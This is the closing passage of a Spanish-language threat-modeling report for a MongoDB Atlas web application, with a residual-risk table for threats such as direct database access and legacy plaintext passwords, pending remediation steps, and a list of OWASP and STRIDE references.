| T-22 Acceso directo a la base | 🔴 Crítico | 🔴 **Crítico** | **Pendiente del equipo:** cambiar credenciales de Atlas y `JWT_SECRET`, restringir IPs. |
| T-23 Contraseñas en texto plano heredadas | 🟠 Alto | 🟠 **Alto** | **Pendiente del equipo:** revisar la colección `users`. |
| T-24 Credenciales en la URL | 🟢 Bajo | 🟢 Bajo | Formularios con `method="post"`. |

Las dos amenazas que siguen altas o críticas (T-22 y T-23) no se pueden resolver desde el código: dependen de acciones en MongoDB Atlas.

## 12. Referencias

1. Shostack, A. *Threat Modeling: Designing for Security*. Wiley, 2014.
2. *Threat Modeling Manifesto*. https://www.threatmodelingmanifesto.org/
3. OWASP Foundation. *Threat Modeling Cheat Sheet*. https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html
4. OWASP Foundation. *OWASP Risk Rating Methodology*. https://owasp.org/www-community/OWASP_Risk_Rating_Methodology
5. Microsoft. *STRIDE threat model* (Microsoft Threat Modeling Tool). https://learn.microsoft.com/azure/security/develop/threat-modeling-tool-threats
6. OWASP Foundation. *File Upload Cheat Sheet*, *Cross Site Scripting Prevention Cheat Sheet*, *JSON Web Token Cheat Sheet*. https://cheatsheetseries.owasp.org/
7. OWASP Foundation. *OWASP Top 10:2025*. https://owasp.org/Top10/2025/
